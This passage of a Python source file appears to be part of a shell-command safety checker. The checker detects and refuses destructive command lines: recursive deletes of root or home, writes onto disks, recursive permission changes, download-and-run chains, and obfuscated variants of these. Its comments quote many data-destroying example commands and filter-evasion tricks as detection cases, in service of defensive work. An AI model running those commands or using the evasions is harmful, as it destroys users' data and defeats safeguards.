    "gdisk": frozenset({"-l"}),
    "sgdisk": frozenset({"-p", "--print", "-v", "--verify", "-i", "--info", "-E", "--end-of-largest", "-L", "-V"}),
}
_PARTED_WRITES = frozenset({"mklabel", "mktable", "mkpart", "mkpartfs", "rm", "resizepart", "resize", "move", "name"})
#: The word after a redirect operator: quoted pieces and plain characters up to a space or an operator.
_REDIRECT_WORD_TEXT = re.compile(r"""(?:'[^']*'|"(?:\\.|[^"\\])*"|\\.|[^\s;&|<>()'"\\])+""")


def _out_redirect_targets(sub: str) -> list[str]:
    """The words the output redirects of the simple command ``sub`` write to (``>``, ``>>``, ``>|``, ``>&``, ``&>``,
    ``2>``, ``<>``), read from its text so that a ``>`` inside quotes (an ``echo`` or a commit message) is text, and one
    glued to the word before it (``cat x>/dev/sda``) is still a redirect."""
    out: list[str] = []
    i, n, quote = 0, len(sub), ""
    while i < n:
        c = sub[i]
        if quote:
            if c == "\\" and quote == '"':
                i += 2
                continue
            if c == quote:
                quote = ""
            i += 1
            continue
        if c == "\\":
            i += 2
            continue
        if c in "'\"":
            quote = c
            i += 1
            continue
        if c == ">" or (c == "<" and sub[i + 1 : i + 2] == ">"):
            j = i + (2 if c == "<" else 1)
            if j < n and sub[j] in ">|&":
                j += 1
            while j < n and sub[j] in " \t":
                j += 1
            if m := _REDIRECT_WORD_TEXT.match(sub, j):
                try:
                    pieces = shlex.split(m.group(0))
                except ValueError:
                    pieces = [m.group(0)]
                out.extend(pieces[:1])
                i = m.end()
                continue
        i += 1
    return out


#: Programs whose operands are written to: every operand (``tee``, ``truncate``) or the last (``cp``, ``mv``).
_WRITES_ALL = frozenset({"tee", "truncate", "sponge"})
_WRITES_LAST = frozenset({"cp", "mv", "install"})
#: The programs a run found by the run scan (_segment_scan) may start with: the ones the delete and disk checks read.
_RUN_PROGRAMS = frozenset(
    {"rm", "find", "git", "chmod", "chown", "chgrp", "rsync", "parted", "wipefs", "dd"}
    | set(_DISK_TOOLS)
    | _WRITES_ALL
    | _WRITES_LAST
)

#: Launchers that run a program named anywhere in their arguments: a text program they name (``find -exec echo``)
#: does not exempt their segment from the raw-text scan (_raw_text_scan).
_ANY_ARG_LAUNCHERS = frozenset({"find", "xargs", "watch", "fd", "fdfind", "parallel"})
#: A _RUN_PROGRAMS word (or ``mkfs*``) followed by a blank, at a word boundary of raw text: the start, a blank, a
#: quote, a shell operator, or a character a program may read a command after (vim ``!``, sed ``/``, ``=``, ``:``,
#: a perl/ruby quote operator's delimiter: ``qx!``, ``q#``, ``%x^``).
_RAW_RUN_START = re.compile(
    r"(?:^|(?<=[\s'\"`;|&(){}\[<>!=:,/#%@^*+$~?]))(?:"
    + "|".join(map(re.escape, sorted(_RUN_PROGRAMS)))
    + r"|mkfs[\w.]*)(?=\s)"
)
#: The program word of a run (_RAW_RUN_START without its boundary): read right after a quote operator's delimiter.
_RAW_RUN_WORD = re.compile(r"(?:" + "|".join(map(re.escape, sorted(_RUN_PROGRAMS))) + r"|mkfs[\w.]*)(?=\s)")
#: A perl/ruby quote operator (``qx.``, ``qw-``, ``q«``, ``%x.``, ``%w-``) with any delimiter that is not a blank or
#: a word character, non-ASCII ones included: a run right after it ends at the delimiter (or its closing bracket).
_RAW_QUOTE_OP = re.compile(r"(?:(?<![\w$@%&])q[qxrw]?|(?<![\w$@%])%[xwWiIqQ]?)([^\s\w])")
_RAW_CLOSERS = {"(": ")", "[": "]", "{": "}", "<": ">", "«": "»", "‹": "›", "“": "”", "‘": "’"}
#: Where a run in raw text ends: a shell operator, a newline, a redirection, a closing paren, brace, bracket or
#: backtick (``%q{rm -rf ~}``, ``q[rm -rf ~]``); in the raw text (not the decoded one) also a quote.
_RAW_RUN_END = re.compile(r"[;|&\n)}\]>`'\"]")
_DECODED_RUN_END = re.compile(r"[;|&\n)}\]>`]")
#: ``${NAME}`` in raw text, read as ``$NAME`` before the runs end at a ``}`` (``rm -rf ${HOME}`` is ``$HOME``); the
#: ``${NAME`` of ``${NAME:-word}`` as ``$NAME `` (the word after it is still read: ``${x:+`rm -rf ~`}``).
_RAW_PARAM = re.compile(r"\$\{(\w+)(\})?")
#: A run reads at most this many words after its program, and this many characters, before its separator: a long
#: argument list (``git add`` of thousands of paths) is not read once per run that a path in it starts.
_RAW_RUN_WORDS = 16
_RAW_RUN_CHARS = 512
#: Options with which any text program (_text_only) may run a command (``ag --pager``): see _raw_exempt.
_RAW_EXEC_OPTS = ("--pager", "--pre", "--hostname-bin")
#: Backslash escapes as a program decodes them: ``\x72``, ``\o162``, ``\d114``, ``\162``, ``\<newline>`` (dropped),
#: ``\n``/``\t`` (a blank), any other ``\c`` (``c``).
_RAW_ESCAPE = re.compile(r"\\(?:x([0-9a-fA-F]{1,2})|o([0-7]{1,3})|d(\d{1,3})|([0-7]{1,3})|(\n)|([nt])|(.))", re.S)
#: Two quoted literals of an argument list (``"rm", "-rf"``, ``'rm','-rf'``, node's ``"rm", ["-rf"``): read as one
#: blank in the decoded text.
_RAW_LIST_SEP = re.compile(r"([\"'])\s*(?::\s*[\w.]{0,16}\s*)?,\s*\[?\s*\1")
#: A sed ``s`` command's delimiter in raw text (``s/``, ``s%``): a run after it may end at the same delimiter.
_RAW_SED_DELIM = re.compile(r"(?:^|(?<=[^\w])|(?<=[/IM]))s([/#%@|,:!+])")
#: How many characters the runs of one command line may read in all, each character charged once and each run
#: charged _RAW_RUN_COST more for its checks (see _RUN_SCAN_BUDGET). Past this it is refused (``scan-budget``).
_RAW_SCAN_BUDGET = 150_000
_RAW_RECURSIVE = frozenset({"-r", "-R", "--recursive"})
_RAW_RUN_COST = 128
#: What a run start costs instead when its program's checks only refuse a write to a disk or a forced push
#: (_PAYLOAD_LIGHT: ``cp``, ``git add``, ``install``): a short check of at most _RAW_RUN_CHARS characters, so a
#: script that names them on every line is read in full.
_RAW_LIGHT_COST = 8


def _raw_recursive(args: list[str]) -> bool:
    return bool(_flag_set(args) & _RAW_RECURSIVE) or any(_long_opt(a, "--recursive", 3) for a in args)


def _raw_param(m: re.Match[str]) -> str:
    return "$" + m[1] + ("" if m[2] else " ")


def _raw_unescape(m: re.Match[str]) -> str:
    x, o, d, octal, newline, blank, other = m.groups()
    if x or o or octal or d:
        return chr(int(x, 16) if x else int(o or octal, 8) if (o or octal) else int(d))
    return "" if newline else " " if blank else other


def _raw_exempt(words: list[str], argv: list[str]) -> bool:
    """A text program (_text_only) not named by a launcher that runs its arguments (_ANY_ARG_LAUNCHERS) and not
    given an option that runs a command (_RAW_EXEC_OPTS: ``ag --pager='...'``, ``rg --pre=...``)."""
    if any(a == o or a.startswith(o + "=") for a in argv for o in _RAW_EXEC_OPTS):
        return False
    return _text_only(argv) and not any(os.path.basename(w) in _ANY_ARG_LAUNCHERS for w in words)


def _raw_run_argv(text: str, start: int, stop: int) -> list[str]:
    """The words of the run from ``start`` to its separator at ``stop``: its program and at most _RAW_RUN_WORDS words
    within _RAW_RUN_CHARS characters (a word cut by that cap is dropped), and for a recursive delete also the run's
    last word (``rm -rf a1 ... a40 ~`` is read as ``rm -rf a1 ... a15 ~``)."""
    end = min(stop, start + _RAW_RUN_CHARS)
    window = text[start:end]
    if end < stop and not text[end].isspace():
        window = window[: max(window.rfind(c) for c in " \t\n")]
    words = window.split()
    rargv, rest = words[: _RAW_RUN_WORDS + 1], words[_RAW_RUN_WORDS + 1 :]
    if (rest or end < stop) and os.path.basename(rargv[0]) == "rm" and _raw_recursive(rargv[1:]):
        tail = text[max(start, stop - _RAW_RUN_CHARS) : stop].split()
        if tail and tail[-1] != rargv[-1]:
            rargv.append(tail[-1])
    return rargv


def _without_messages(sub: str, argv: list[str]) -> str:
    """``sub`` with the ``-m``/``--message`` values of a message program (``hg commit -m '...'``) taken out."""
    if not argv or os.path.basename(argv[0]) not in _MESSAGE_PROGRAMS:
        return sub
    for opt, value in zip(argv, argv[1:], strict=False):
        if opt in _MESSAGE_OPTS:
            raw = next((q for q in (shlex.quote(value), f"'{value}'", f'"{value}"', value) if q in sub), "")
            sub = sub.replace(raw, " ", 1) if raw else sub
    return sub


def _raw_text_scan(sub: str, words: list[str], argv: list[str], dirs: _Dirs, home: str) -> str | None:
    """The backstop behind the word readings (_run_scan): in the raw text of a non-text program's command line
    (quotes and backslashes included), and again with its escapes decoded and its quotes removed (``\\x72m``,
    ``r""m``, ``true\\nrm``), every run from a _RUN_PROGRAMS word to the next separator is checked as if it were the
    command, so ``find -exec sed 's/.*/rm -rf ~/e'``, ``vim -c 'g/x/!rm -rf ~'`` or ``tar -xF'rm -rf ~'`` is refused
    whatever the program and its syntax. A run after a sed ``s`` delimiter also ends at that delimiter (``~/e`` is
    ``~``). Text programs (_raw_exempt) and message values (_without_messages) are not read."""
    if _raw_exempt(words, argv):
        return None
    raw = _RAW_PARAM.sub(_raw_param, _without_messages(sub, argv))
    unescaped = _RAW_LIST_SEP.sub(" ", _RAW_ESCAPE.sub(_raw_unescape, raw))
    decoded = _RAW_PARAM.sub(_raw_param, unescaped.replace("'", "").replace('"', ""))
    budget = _RAW_SCAN_BUDGET
    seen: set[str] = set()
    for text, ends in ((raw, _RAW_RUN_END), (decoded, _DECODED_RUN_END)):
        if text is not raw and text == raw:
            continue
        delims: dict[str, int] = {}
        for m in _RAW_SED_DELIM.finditer(text):
            delims.setdefault(m.group(1), m.start())
        stops = [e.start() for e in ends.finditer(text)]
        starts = {m.start(): (m.group(0), "") for m in _RAW_RUN_START.finditer(text)}
        for q in _RAW_QUOTE_OP.finditer(text):
            at = (
                q.end()
                + len(text[q.end() : q.end() + _RAW_RUN_CHARS])
                - len(text[q.end() : q.end() + _RAW_RUN_CHARS].lstrip(" \t"))
            )
            if w := _RAW_RUN_WORD.match(text, at):
                starts[w.start()] = (w.group(0), _RAW_CLOSERS.get(q.group(1), q.group(1)))
        covered = 0  # the text before this was charged already: each character is charged once
        for start in sorted(starts):
            word, closer = starts[start]
            i = bisect.bisect_left(stops, start + len(word))
            stop = stops[i] if i < len(stops) else len(text)
            if word in _PAYLOAD_LIGHT:
                budget -= _RAW_LIGHT_COST
            else:
                budget -= max(0, min(stop, start + _RAW_RUN_CHARS) - max(start, covered))
                covered = max(covered, min(stop, start + _RAW_RUN_CHARS))
                budget -= _RAW_RUN_COST  # per run start, read or not: n starts cost n checks' worth
            if budget < 0:
                return "scan-budget"
            run = " ".join(_raw_run_argv(text, start, stop))
            runs = [run, *(run[: run.find(c)] for c, at in delims.items() if at < start and c in run)]
            # a run right after a punctuation delimiter (``qx!rm -rf ~!``, ``qx.rm -rf ~.``, ``q#...#``) also ends at
            # that delimiter: its first one after the program word, or its last one (``qx-rm -rf ~-``)
            before = text[start - 1] if start else ""
            if not closer and before and not before.isspace() and not before.isalnum() and before != "/":
                closer = before
            if closer and closer in run:
                runs += [run[: run.find(closer)], run[: run.find(closer, len(word))], run[: run.rfind(closer)]]
            for r in runs:
                if r in seen:
                    continue  # the decoded text repeats most runs of the raw one
                seen.add(r)
                rargv = r.split()
                hit = (
                    _rm_check(rargv, dirs, home)
                    or _find_check(rargv, dirs, home)
                    or _git_push_check(rargv)
                    or _destroy_check(rargv, r, home, dirs)
                )
                if hit:
                    return hit
    return None


#: A quoted literal in a word or a heredoc body (``"..."``/``'...'``): the strings a program's code passes on.
_PAYLOAD_LITERAL = re.compile(r"\"((?:[^\"\\]|\\.)*)\"|'((?:[^'\\]|\\.)*)'", re.S)
#: A literal that may be a command line: a _RUN_PROGRAMS word or a cd at a word boundary (``rm${IFS}-rf``,
#: ``{rm,-rf,~}``, ``cd;rm``).
_PAYLOAD_RUN_WORD = re.compile(
    r"(?<![\w.-])(?:" + "|".join(map(re.escape, sorted({*_RUN_PROGRAMS, "cd", "pushd"}))) + r"|mkfs[\w.]*)(?![\w-])"
)
#: An ANSI-C quoted blank (``$'\t'``, ``$' '``): a word separator once the shell has read it.
_PAYLOAD_ANSI_BLANK = re.compile(r"\$'(?:\\[tnv]|\s)+'")
#: (depth, cwd) of the quoted-literal check in progress (see _payload_line_check); None outside check_parse.
_PAYLOAD_STATE: ContextVar[tuple[int, str | None] | None] = ContextVar("_PAYLOAD_STATE", default=None)
_PAYLOAD_MAX_DEPTH = 2
#: What each literal checked as a command line costs of _RAW_SCAN_BUDGET on top of its length (a whole check).
_PAYLOAD_LITERAL_COST = 512
#: What a literal costs instead when every program it names is one whose checks only refuse a write to a disk or a
#: forced push (``print("step 3: git add done")``, ``console.log("git tag v1")``): its check is a short one.
_PAYLOAD_LIGHT_COST = 64
_PAYLOAD_LIGHT = frozenset({"git", "cd", "pushd"} | _WRITES_ALL | _WRITES_LAST)
#: Arguments the raw-text scan reads code with: a program that is not a text one (see _raw_exempt).
_CODE_ARGV = ["sh"]


def _payload_line_check(texts: list[str], extra: list[str] | None, home: str) -> str | None:
    """The quoted literals of a program's arguments or heredoc body that name a _RUN_PROGRAMS word or a cd, each
    checked whole as a command line of its own (:func:`check`, with its `$IFS` and brace readings and its cd tracking):
    ``os.system("rm${IFS}-rf${IFS}/")``, ``system("{rm,-rf,~}")`` or ``system("cd / && rm -rf *")`` run those lines.
    Literals in literals are read _PAYLOAD_MAX_DEPTH levels deep; past _RAW_SCAN_BUDGET it is refused."""
    depth, cwd = _PAYLOAD_STATE.get() or (0, None)
    if depth >= _PAYLOAD_MAX_DEPTH:
        return None
    budget = _RAW_SCAN_BUDGET
    seen: set[str] = set()
    for text in texts:
        for m in _PAYLOAD_LITERAL.finditer(_PAYLOAD_ANSI_BLANK.sub(" ", text)):
            literal = m.group(1) if m.group(1) is not None else m.group(2)
            if literal in seen or not _PAYLOAD_RUN_WORD.search(literal):
                continue
            seen.add(literal)
            light = all(w[0] in _PAYLOAD_LIGHT for w in _PAYLOAD_RUN_WORD.finditer(literal))
            budget -= len(literal) + (_PAYLOAD_LIGHT_COST if light else _PAYLOAD_LITERAL_COST)
            if budget < 0:
                return "scan-budget"
            token = _PAYLOAD_STATE.set((depth + 1, cwd))
            try:
                hit = _check_parse(literal, extra, cwd, home)[0]
            finally:
                _PAYLOAD_STATE.reset(token)
            if hit:
                return hit
    return None


def _heredoc_code_scan(heredocs: list[Heredoc], kind: str, extra: list[str] | None, dirs: _Dirs) -> str | None:
    """The bodies of the heredocs an interpreter other than a shell runs as its program (``python3 <<'EOF'``,
    ``cat <<'EOF' | perl``; a shell's is parsed as a script): read by the raw-text scan and the quoted-literal check."""
    if kind != "other":
        return None
    for h in heredocs:
        hit = _raw_text_scan(h.body, [], _CODE_ARGV, dirs, dirs.home) or _payload_line_check([h.body], extra, dirs.home)
        if hit:
            return hit
    return None


#: The command after a pipe operator, its leading ``&`` (``|&``), blanks and group openers skipped (``| (at now)``).
_PIPE_CONSUMER = re.compile(r"[\s&({]*([^;&|\n(){}]*)")


def _pipe_offsets(text: str) -> Iterator[int]:
    """The offsets of the ``|``/``|&`` operators of ``text`` outside quotes (``||`` is not one)."""
    quote = ""
    i, n = 0, len(text)
    while i < n:
        c = text[i]
        if quote:
            if c == quote:
                quote = ""
            elif c == "\\" and quote == '"':
                i += 1
        elif c == "\\":
            i += 1
        elif c in "'\"":
            quote = c
        elif c == "|":
            if i + 1 < n and text[i + 1] == "|":
                i += 2
                continue
            yield i
        i += 1


#: The separators of a ``parallel`` command from its argument lists: with one the input is not the command.
_PARALLEL_ARG_SEPS = frozenset({":::", "::::", ":::+", "::::+"})
#: The text of a pipe's consumer up to the next separator, braces included (``xargs -I{} sh -c {}``).
_PIPE_SEGMENT = re.compile(r"[^;&|\n]*")


def _consumer_runs_stdin(clean: str, m: re.Match[str], argv: list[str]) -> bool:
    """The command ``m`` matched after a pipe runs what arrives on stdin as code: a scheduler (_schedules_stdin), a
    shell or interpreter with no code argument (_runs_stdin_as_code: ``| perl``, ``| python3 -``, ``| . /dev/stdin``),
    ``parallel`` with no ``:::`` and no command or an interpreter one, an ``xargs sh -c {}``
    (_xargs_runs_input_as_code), or a process substitution of one (``| tee >(sh)``)."""
    name = os.path.basename(argv[0])
    if _schedules_stdin(argv):
        return True
    if _is_interpreter(name) or name in _STDIN_SPECS:
        return _runs_stdin_as_code([name, *argv[1:]])
    if name == "parallel":
        if any(a in _PARALLEL_ARG_SEPS for a in argv):
            return False
        cmd = [a for a in argv[1:] if not a.startswith("-") and not a.isdigit()]
        return not cmd or _is_interpreter(os.path.basename(cmd[0]))
    if name == "xargs" and _xargs_runs_input_as_code(_tokens(_PIPE_SEGMENT.match(clean, m.start(1)).group())):
        return True
    if not m.group(1).rstrip().endswith(">") or not clean.startswith("(", m.end()):
        return False
    inner = _PIPE_CONSUMER.match(clean, m.end())
    sub = _command_argv(_tokens(inner.group(1))) if inner and inner.group(1).strip() else []
    return bool(sub) and _consumer_runs_stdin(clean, inner, sub)


def _pipe_producer_scan(clean: str, dirs: _Dirs) -> str | None:
    """Before each pipe into a program that runs its stdin as code (_consumer_runs_stdin), the whole text up to it
    is read by the raw-text scan: the parsed pipelines lose the producer of a group or compound command (``{ echo
    'rm -rf ~'; true; } | at now``, ``f | sh``) and a grouped consumer (``echo 'rm -rf ~' | (at now)``). Each stretch
    of text is read once."""
    start = 0
    for i in _pipe_offsets(clean):
        m = _PIPE_CONSUMER.match(clean, i + 1)
        argv = _command_argv(_tokens(m.group(1))) if m and m.group(1).strip() else []
        if not argv:
            continue
        if not _consumer_runs_stdin(clean, m, argv):
            continue
        hit = _raw_text_scan(clean[start:i], [], _CODE_ARGV, dirs, dirs.home)
        if hit:
            return hit
        start = i
    return None


def _flag_set(args: list[str]) -> set[str]:
    """The flags among ``args``, a cluster of short ones taken apart (``-af`` is ``-a`` and ``-f``), a long one without
    its ``=value``."""
    out: set[str] = set()
    for a in args:
        if a == "--":
            break
        if a.startswith("--"):
            out.add(a.partition("=")[0])
        elif a.startswith("-") and len(a) > 1:
            out.update("-" + c for c in a[1:])
    return out


def _is_block_device(path: str) -> bool:
    # /dev//sda, //dev/sda, /dev/./sda and /dev/../dev/sda are /dev/sda (normpath keeps a leading //, so collapse first)
    return bool(_BLOCK_DEVICE.match(os.path.normpath(re.sub(r"/{2,}", "/", path))))


def _block_device_check(argv: list[str], sub: str, known: dict[str, tuple[str, ...]]) -> str | None:
    """Output redirected onto a disk, or a program that wipes, relabels or copies onto one. ``sub`` is the simple
    command's text with the redirections still in (``argv`` is its normalised program and arguments); ``known`` the
    variables the line set (``D=/dev/sda; cat x > $D``)."""
    for target in _out_redirect_targets(sub):
        if any(_is_block_device(t) for t in _resolve_target(target, known)):
            return "block-device-write"
    if not argv:
        return None
    name, args = os.path.basename(argv[0]), _without_redirects(argv[1:])
    args = [r for a in args for r in _resolve_target(a, known)]
    devices = [a for a in args if _is_block_device(a)]
    if not devices:
        return None
    flags = _flag_set(args)
    if name in _DISK_TOOLS:
        return None if flags and flags <= _DISK_TOOLS[name] else "block-device-write"
    if name == "parted":  # the subcommand may be one quoted word with its arguments (`'mklabel gpt'`)
        return "block-device-write" if _PARTED_WRITES & {w for a in args for w in a.split()} else None
    if name == "wipefs":  # lists signatures unless told to erase them (-n / --no-act is the dry run)
        erase = flags & {"-a", "--all", "-o", "--offset"}
        return "block-device-write" if erase and not flags & {"-n", "--no-act"} else None
    operands = [a for a in args if not a.startswith("-")]
    if name in _WRITES_ALL and devices:
        return "block-device-write"
    if name in _WRITES_LAST and operands and _is_block_device(operands[-1]):
        return "block-device-write"
    return None


#: chmod's own options: any other word that starts with ``-`` (``-w``, ``-x``, ``-rwx``) is a symbolic mode.
_CHMOD_OPTION = re.compile(r"^-[RfvcHLPh]+$")


def _destroy_check(argv: list[str], sub: str, home: str, dirs: _Dirs) -> str | None:
    """Recursive chmod/chown/chgrp on /, ~ or $HOME (relative targets read where the line may be, variables as the line
    set them), ``rsync --delete`` into one of them, and writes onto a disk."""
    hit = _block_device_check(argv, sub, dirs.known)
    if hit or not argv:
        return hit
    name, args = os.path.basename(argv[0]), _without_redirects(argv[1:])
    if name in ("chmod", "chown", "chgrp"):
        recursive, past = False, False
        positional: list[str] = []
        for a in args:
            if past:
                positional.append(a)
            elif a == "--":
                past = True
            elif a.startswith("--"):
                recursive = recursive or _long_opt(a, "--recursive", 5)  # ``--re`` may be --reference
            elif a.startswith("-") and len(a) > 1 and (name != "chmod" or _CHMOD_OPTION.match(a)):
                recursive = recursive or "R" in a
            else:
                positional.append(a)  # for chmod a minus-form mode (-w, -x) is the first of these
        targets = positional if any(a.startswith("--reference") for a in args) else positional[1:]
        if recursive:
            for t in (r for raw in targets for r in _resolve_target(raw, dirs.known)):
                if _delete_rule_in(t, dirs, home):
                    return f"{name}-recursive-root"
    elif name == "rsync" and any(a == "--del" or a.startswith("--delete") for a in args):
        operands = [a for a in args if not a.startswith("-")]
        dest = operands[-1] if len(operands) > 1 else ""
        remote = ":" in dest.split("/", 1)[0]  # host:path is another machine's
        if not remote:
            for t in _resolve_target(dest, dirs.known):
                if t and _delete_rule_in(t, dirs, home):  # a relative destination is read where the line may be
                    return "rsync-delete-root"
    return None


def _download_targets(argv: list[str], sub: str) -> list[str]:
    """The files a download command line writes: ``curl -o F`` / ``-oF``, ``wget -O F`` (also in a cluster, ``-qO F``),
    the url's own file name for ``curl -O`` and for ``wget`` without ``-O`` (under ``--output-dir`` / ``-P`` when given)
    and a redirect (``curl x > F``)."""
    name = os.path.basename(argv[0]) if argv else ""
    if name not in _FETCHERS:
        return []
    out: list[str] = []
    letter = {"curl": "o", "wget": "O"}.get(name, "")
    args = argv[1:]
    named = remote_name = False
    prefix = ""
    for i, a in enumerate(args):
        nxt = args[i + 1] if i + 1 < len(args) else ""
        if a.startswith("--"):
            key, eq, value = a.partition("=")
            if key in ("--output", "--output-document"):
                named = True
                out.append(value if eq else nxt)
            elif key in ("--remote-name", "--remote-name-all"):
                remote_name = True
            elif key in ("--output-dir", "--directory-prefix"):
                prefix = value if eq else nxt
        elif a == "-P" and name == "wget":
            prefix = nxt
        elif letter and a.startswith("-") and len(a) > 1 and a.endswith(letter) and nxt:
            named = True
            out.append(nxt)
        elif letter and a.startswith("-") and len(a) > 2 and (at := a.find(letter, 1)) > 0:
            named = True  # the name glued to the flag: -oFILE, -qOFILE
            out.append(a[at + 1 :])
        elif name == "curl" and a.startswith("-") and len(a) > 1 and a.endswith("O"):
            remote_name = True  # -O, -LO, -fsSLO: saved under the url's file name
    if not named and (remote_name or name == "wget"):  # wget always saves under it; curl only with -O
        for a in args:
            if "://" in a and not a.startswith("-"):
                out.append(urlsplit(a).path.rstrip("/").rsplit("/", 1)[-1] or "index.html")
    if prefix:
        out = [t if t.startswith("/") else os.path.join(prefix, t) for t in out]
    out += _out_redirect_targets(sub)
    return [t for t in out if t and t != "-" and not t.startswith("&")]


def _download_run_check(argv: list[str], fetched: set[str]) -> str | None:
    """A later command of the same line that runs a file an earlier one downloaded (``curl -o f URL && bash f``,
    ``wget -qO f URL; . f``, ``curl URL > f && ./f``)."""
    if not argv or not fetched:
        return None
    seen = {os.path.normpath(f) for f in fetched}
    name = os.path.basename(argv[0])
    if _is_interpreter(name):
        operands = [a for a in _without_redirects(argv[1:]) if not a.startswith("-")]
        if operands and os.path.normpath(operands[0]) in seen:
            return "download-and-run"
    elif os.path.normpath(argv[0]) in seen:
        return "download-and-run"
    return None


#: ``$(echo WORDS)`` / ```echo WORDS``` with nothing but literal words: what a delete or push really gets.
_STATIC_ECHO = re.compile(
    r"\$\(\s*echo\s+(?:-[neE]+\s+)*([^()$`;&|<>\"']*?)\s*\)|`\s*echo\s+(?:-[neE]+\s+)*([^`$;&|<>\"']*?)\s*`"
)


def _resolve_echo(sub: str) -> str:
    return _STATIC_ECHO.sub(lambda m: m.group(1) if m.group(1) is not None else (m.group(2) or ""), sub)


#: A whole word that is one variable, optionally followed by a path: ``$X``, ``${X}``, ``$X/build``.
_WHOLE_VAR = re.compile(r"^\$\{?(\w+)\}?(/.*)?$")
#: Values a variable can hold and still be read statically: literals, and $HOME / $PWD (see _delete_target_rule).
_KNOWN_VALUE = re.compile(r"^(?:[^$`]*|\$\{?(?:HOME|PWD)\}?(?:/.*)?)$")


#: ``${X:-d}`` / ``${X-d}`` / ``${X:=d}`` / ``${X=d}``: X's value, or d when X is unset (or empty); ``${X:+d}`` /
#: ``${X+d}``: d when X is set; ``${X:?msg}`` stops the script when X is unset (no default).
_DEFAULTED_VAR = re.compile(r"^\$\{(\w+)(:?[-=+?])([^}]*)\}(/.*)?$")
#: What a variable may hold besides the literals the line gave it: something this does not follow.
_UNKNOWN = "\0?"
#: Commands whose operands (or flags) name the variables they set.
_NAMED_WRITERS = frozenset({"read", "mapfile", "readarray", "unset", "getopts", "let"})
#: Commands that may set any variable: the code they run is not followed, so every known variable may also hold
#: something else afterwards (what it held stays possible).
_ANY_WRITERS = frozenset({"eval", "source", "."})


#: Every ``NAME=`` that starts a word, and the ones that are a statement of their own at the top level of the line
#: (``X=/;``, ``X=/`` at the start or end, one per line): only those are certain to run, in order, and to stay.
_ANY_ASSIGN = re.compile(r"(?:^|(?<=[\s;&|(){]))(\w+)\+?=")
_PLAIN_ASSIGN = re.compile(r"(?:^|(?<=[;\n]))[ \t]*(\w+)\+?=\S*[ \t]*(?=;|\n|$)")


def _conditional_names(clean: str) -> set[str]:
    """The variables the command line assigns anywhere but as a plain top-level statement (after ``&&`` / ``||``, in a
    ``then`` / ``else`` / ``do`` branch, a ``case`` arm, a function body, a ``( ... )`` or ``{ ... }`` group, a pipeline
    stage, a background command, ahead of a command): that assignment may not run, or may not stay. An assignment to one
    of them keeps the values the variable held before and adds "unknown", instead of replacing them."""
    plain = {m.start(1) for m in _PLAIN_ASSIGN.finditer(clean)}
    return {m.group(1) for m in _ANY_ASSIGN.finditer(clean) if m.start(1) not in plain}


def _merge_known(snapshots: list[dict[str, tuple[str, ...]]]) -> dict[str, tuple[str, ...]]:
    """What the line may have set at any of several points (a substitution that came from more than one sub): a
    variable holds every value any of them gave it."""
    merged: dict[str, tuple[str, ...]] = {}
    for snap in snapshots:
        for name, values in snap.items():
            merged[name] = tuple(dict.fromkeys((*merged.get(name, ()), *values)))
    return merged


def _note_vars(
    known: dict[str, tuple[str, ...]],
    tokens: list[str],
    argv: list[str],
    conditional: set[str] | frozenset[str] = frozenset(),
) -> None:
    """Record what the simple command ``tokens`` assigns, so a later delete of ``$X`` is read as what it holds:
    ``X=/``, ``Y=$X`` (a copy of a known one), ``export X=/``, ``for X in a b``. A value the shell computes
    (``X=$(..)``, ``for X in *``) is forgotten. ``read X``, ``unset X``, ``printf -v X``, ``let X=..`` and
    ``declare -n`` forget the names they write and leave the others as they were; ``eval`` and ``source`` may write
    any, so each known variable may now also hold something unknown."""
    words = _past_reserved(tokens)
    while words and words[0] in ("time", "-p"):  # `time X=/` still sets X
        words = words[1:]
    name0 = os.path.basename(argv[0]) if argv else ""
    first = os.path.basename(words[0]) if words else ""  # `eval` is unwrapped out of argv
    operands = [a for a in argv[1:] if not a.startswith("-")]
    flags = [a for a in argv[1:] if a.startswith("-")]
    if name0 in _ANY_WRITERS or first in _ANY_WRITERS:
        for n, values in known.items():
            if _UNKNOWN not in values:
                known[n] = (*values, _UNKNOWN)
        return
    if name0 in _NAMED_WRITERS or first in _NAMED_WRITERS:
        written = [a.partition("=")[0] for a in operands if a.partition("=")[0].isidentifier()]
        if name0 == "let":  # `let X=1 Y+=2`
            written = [m.group(1) for a in operands if (m := re.match(r"^(\w+)(?:[-+*/%&|^]|<<|>>)?=", a))]
        elif name0 == "read" and not written:
            written = ["REPLY"]
        elif name0 == "getopts":
            written += ["OPTARG", "OPTIND"]
        for n in written:
            known.pop(n, None)
        return
    if name0 == "printf" and "-v" in argv:
        i = argv.index("-v")
        if i + 1 < len(argv):
            known.pop(argv[i + 1].partition("[")[0], None)
        return
    if name0 in ("declare", "typeset", "local") and any("n" in f for f in flags if not f.startswith("--")):
        for a in operands:  # a nameref: what it names is no longer what it was set to
            known.pop(a.partition("=")[0], None)
        return
    for w in words:
        if m := re.match(r"^(\w+)\+=", w):  # `X+=more` changes X to something this does not follow
            known.pop(m.group(1), None)
    assigns: list[str] = []
    if words and all(_is_assignment(w) for w in words):
        assigns = words
    elif name0 in ("export", "declare", "typeset", "local", "readonly"):
        assigns = [w for w in argv[1:] if _is_assignment(w)]
    for w in assigns:
        name, _, value = w.partition("=")
        values = _resolve_target(value, known)
        good = [v for v in values if _KNOWN_VALUE.match(v)]
        if name in conditional:  # this assignment may not run: what X held stays possible, and so does "unset"
            known[name] = tuple(dict.fromkeys((*known.get(name, ()), *good, _UNKNOWN)))
        elif good and len(good) == len(values):
            known[name] = tuple(values)
        elif good:  # a copy of a variable that may also hold something unknown
            known[name] = (*good, _UNKNOWN)
        else:
            known.pop(name, None)
    if tokens[:1] == ["for"] and len(tokens) > 3 and tokens[2] == "in" and tokens[1].isidentifier():
        items = tokens[3:]
        if all(_KNOWN_VALUE.match(i) and not any(c in i for c in "*?[{") for i in items):
            known[tokens[1]] = tuple(items)
        else:
            known.pop(tokens[1], None)


def _resolve_target(t: str, known: dict[str, tuple[str, ...]]) -> list[str]:
    """``t`` with a variable it starts with replaced by every value it may hold: the known ones, and for
    ``${X:-default}`` the default as well (X may be unset); unchanged when it is not known."""
    if m := _DEFAULTED_VAR.match(t):
        name, op, default, rest = m.group(1), m.group(2), m.group(3), m.group(4) or ""
        out = [default + rest] if "?" not in op else []  # `${X:?}` stops the script instead of falling back
        if "+" not in op:  # `${X:+d}` is d or nothing, never X's own value
            out += [v + rest for v in known.get(name, ()) if v != _UNKNOWN]
        return out or [t]
    m = _WHOLE_VAR.match(t)
    if m and m.group(1) in known:
        values, rest = known[m.group(1)], m.group(2) or ""
        out = [v + rest for v in values if v != _UNKNOWN]
        if _UNKNOWN in values:
